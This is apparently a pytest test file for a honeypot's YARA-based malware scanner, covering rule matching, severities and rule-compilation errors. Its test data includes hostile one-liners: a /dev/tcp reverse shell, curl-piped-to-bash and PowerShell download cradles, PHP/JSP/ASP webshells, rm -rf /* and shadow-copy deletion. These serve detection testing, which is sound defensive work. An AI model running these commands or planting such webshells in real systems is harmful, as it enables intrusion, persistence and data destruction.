from pathlib import Path

import pytest

from honeypot.malware_analysis.identify import identify
from honeypot.malware_analysis.scanner import (
    CompiledRules,
    Match,
    RuleError,
    RuleScanner,
    compile_rules,
)
from tests.samples import DROPPER, EICAR, elf, pe


@pytest.fixture(scope="module")
def rules() -> CompiledRules:
    return compile_rules()


@pytest.fixture(scope="module")
def scanner(rules: CompiledRules) -> RuleScanner:
    return RuleScanner(rules.data)


def names(scanner: RuleScanner, data: bytes, filename: str = "") -> set[str]:
    return {match.rule for match in scanner.scan(data, identify(data, filename), filename).matches}


def xored(text: bytes, key: int = 0x22) -> bytes:
    return bytes(byte ^ key for byte in text)


@pytest.mark.parametrize(
    ("data", "expected"),
    [
        (EICAR, "eicar_test_file"),
        (DROPPER, "download_and_run"),
        (elf(xored(b"TSource Engine Query\0") + xored(b"/bin/busybox\0")), "mirai"),
        (elf(b"HOLD Flooding %s\0LOLNOGTFO\0KILLATTK\0"), "gafgyt"),
        (elf(b"NOTICE %s :GETSPOOFS\0NOTICE %s :KILLALL\0"), "tsunami"),
        (elf(b"BB2FA36AAA9541F0"), "xorddos"),
        (elf(b"[ss][/ss][hp][/hp]dht.transmissionbt.com"), "mozi"),
        (elf(b"lib_mysqludf_sys"), "mysql_command_function"),
        (elf(b"Pg_magic_func\0system\0"), "postgresql_command_function"),
        (elf(b"XMRig 6\0donate-level\0randomx\0"), "xmrig"),
        (elf(b"UPX!\0http://upx.sf.net"), "upx_packed"),
        (pe(b"WNcry@2ol7\0tasksche.exe"), "wannacry"),
        (pe(b"ReflectiveLoader"), "reflective_loader"),
        (b'{"pools": [{"url": "stratum+tcp://pool.example:3333"}]}', "miner_pool"),
        (b"wget http://x/xmrig.tar.gz && tar xf xmrig.tar.gz\n", "miner_download"),
        (b"cd /tmp; wget http://$H/a.mips http://$H/a.mpsl http://$H/a.arm7 http://$H/a.x86\n",
         "multi_architecture_dropper"),
        (b"curl -s http://x/y.sh | bash\n", "download_piped_to_shell"),
        (b"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n", "reverse_shell"),
        (b"echo aWQK | base64 -d | sh\n", "encoded_command"),
        (b"echo x | crontab -\n", "persistence"),
        (b"* * * * * root curl -fsSL http://x/y | sh\n", "scheduled_download"),
        (b"echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB' >> /root/.ssh/authorized_keys\n",
         "authorized_key"),
        (b"iptables -F\n", "removes_defences"),
        (b"pkill -f kdevtmpfsi\n", "removes_rivals"),
        (b"export HISTFILE=/dev/null; history -c\n", "covers_tracks"),
        (b"chattr -ia /etc/crontab\n", "immutable_files"),
        (b"cat ~/.ssh/known_hosts; ls ~/.ssh/id_rsa; ssh -o BatchMode=yes $h 'id'\n",
         "spreads_over_ssh"),
        (b"rm -rf /*\n", "wipes_system"),
        (b"<?php @eval($_POST['c']); ?>", "php_webshell"),
        (b"<?php eval(gzinflate(base64_decode('x'))); ?>", "php_obfuscated"),
        (b"<?php $c=$_GET['c']; echo shell_exec($c); ?>", "php_command_execution"),
        (b"<?php copy($_FILES['f']['tmp_name'], 'x'); ?>", "php_uploader"),
        (b"<?php $x='FilesMan'; ?>", "known_webshell"),
        (b'<%@ page import="java.io"%><% Runtime.getRuntime().exec(request.getParameter("c")); %>',
         "jsp_webshell"),
        (b'<%@ Language="VBScript" %><% eval request("c") %>', "asp_webshell"),
        (b"@echo off\r\nvssadmin delete shadows /all /quiet\r\n", "deletes_backups"),
        (b"powershell IEX (New-Object Net.WebClient).DownloadString('http://x/y')",
         "powershell_download"),
        (b"powershell -nop -enc " + b"QUJD" * 20, "powershell_encoded"),
        (b"%PDF-1.7 /OpenAction /JavaScript", "pdf_runs_code"),
        (b"All your data is backed up. Pay 0.01 BTC to " + b"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa",
         "ransom_note"),
    ],
)  # fmt: skip
def test_rules_match(scanner: RuleScanner, data: bytes, expected: str) -> None:
    assert expected in names(scanner, data)


@pytest.mark.parametrize(
    "data",
    [
        elf(b"/bin/busybox \0/proc/net/tcp\0"),
        elf(b"$Info: This file is packed"),
        b"#!/bin/sh\nset -e\nmake && make install\n",
        b"<?php echo htmlspecialchars($_GET['name']); ?>",
        b"Dear all, the files are attached. Regards\n",
        b"apt-get install curl\nsystemctl restart nginx\n",
        b"rm -rf /tmp/build\n",
        b"%PDF-1.4 /Type /Catalog",
    ],
)
def test_harmless_files_match_nothing(scanner: RuleScanner, data: bytes) -> None:
    assert names(scanner, data) == set()


def test_matches_describe_themselves(scanner: RuleScanner) -> None:
    (match,) = scanner.scan(EICAR, identify(EICAR)).matches
    assert (match.namespace, match.severity, match.family) == ("builtin", "high", "eicar")
    assert match.evidence == ("$EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$",)


def test_every_rule_describes_itself() -> None:
    text = "\n".join(
        path.read_text() for path in Path("src/honeypot/malware_analysis/rules").glob("*.yar")
    )
    for part in text.split("\nrule ")[1:]:
        for key in ('description = "', 'severity = "', 'category = "'):
            assert key in part.split("condition:")[0], part[:40]


def write(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)
    return path


def scan_with(paths: list[Path], data: bytes, filename: str = "") -> list[Match]:
    scanner = RuleScanner(compile_rules(paths).data)
    matches = scanner.scan(data, identify(data, filename), filename).matches
    return [match for match in matches if match.namespace != "builtin"]


def test_rules_of_the_operator(tmp_path: Path) -> None:
    write(tmp_path / "a" / "mine.yar", 'rule a { strings: $a = "needle" condition: $a }')
    write(
        tmp_path / "b" / "mine.YARA",
        'rule a { meta: score = 80 malware_family = "Foo" malware = "x" condition: true }',
    )
    write(tmp_path / "b" / "notes.txt", "not a rule")
    matches = scan_with([tmp_path], b"a needle")
    assert [(m.rule, m.namespace, m.severity, m.family) for m in matches] == [
        ("a", "mine", "medium", ""),
        ("a", "mine-2", "high", "foo"),
    ]


def test_variables_of_public_rule_sets(tmp_path: Path) -> None:
    rule = write(
        tmp_path / "v.yar",
        'rule v { condition: extension == ".php" and filename == "x.php" and '
        'filepath contains "up/" and file_type == "php" and owner == "" }',
    )
    assert scan_with([rule], b"<?php ?>", "up/x.php")
    assert not scan_with([rule], b"<?php ?>", "up/y.php")


@pytest.mark.parametrize(
    ("severity", "expected"),
    [('severity = "Critical"', "high"), ("score = 45", "medium"), ("score = 5", "low"),
     ('severity = "odd"', "medium")],
)  # fmt: skip
def test_severities(tmp_path: Path, severity: str, expected: str) -> None:
    rule = write(tmp_path / "s.yar", f"rule s {{ meta: {severity} condition: true }}")
    assert scan_with([rule], b"x")[0].severity == expected


def test_rules_that_cannot_be_used(tmp_path: Path) -> None:
    with pytest.raises(RuleError, match="not found"):
        compile_rules([tmp_path / "missing.yar"])
    with pytest.raises(RuleError, match=r"no \.yar or \.yara files"):
        compile_rules([tmp_path])
    broken = write(tmp_path / "broken.yar", "rule x { condition: nonsense }")
    with pytest.raises(RuleError, match=r"invalid YARA rules in .*broken\.yar"):
        compile_rules([broken])
    including = write(tmp_path / "include.yar", 'include "/etc/passwd"')
    with pytest.raises(RuleError, match="invalid YARA rules"):
        compile_rules([including])


def test_systems_that_forbid_generated_code(monkeypatch: pytest.MonkeyPatch) -> None:
    panic = type("PanicException", (BaseException,), {})

    class Compiler:
        def __init__(self, **_options: bool) -> None: ...

        def define_global(self, name: str, value: str) -> None: ...

        def new_namespace(self, name: str) -> None: ...

        def add_source(self, source: str, origin: str = "") -> None: ...

        def build(self) -> None:
            raise panic("unable to make memory executable\n\nCaused by: ...")

    monkeypatch.setattr("yara_x.Compiler", Compiler)
    with pytest.raises(RuleError, match=r"cannot compile rules here: unable .* executable$"):
        compile_rules()


def test_the_id_changes_with_the_rules(tmp_path: Path, rules: CompiledRules) -> None:
    assert compile_rules().id == rules.id
    first = write(tmp_path / "x.yar", "rule x { condition: true }")
    one = compile_rules([first])
    assert one.id != rules.id
    assert one.count == rules.count + 1
    first.write_text("rule x { condition: false }")
    assert compile_rules([first]).id not in (one.id, rules.id)
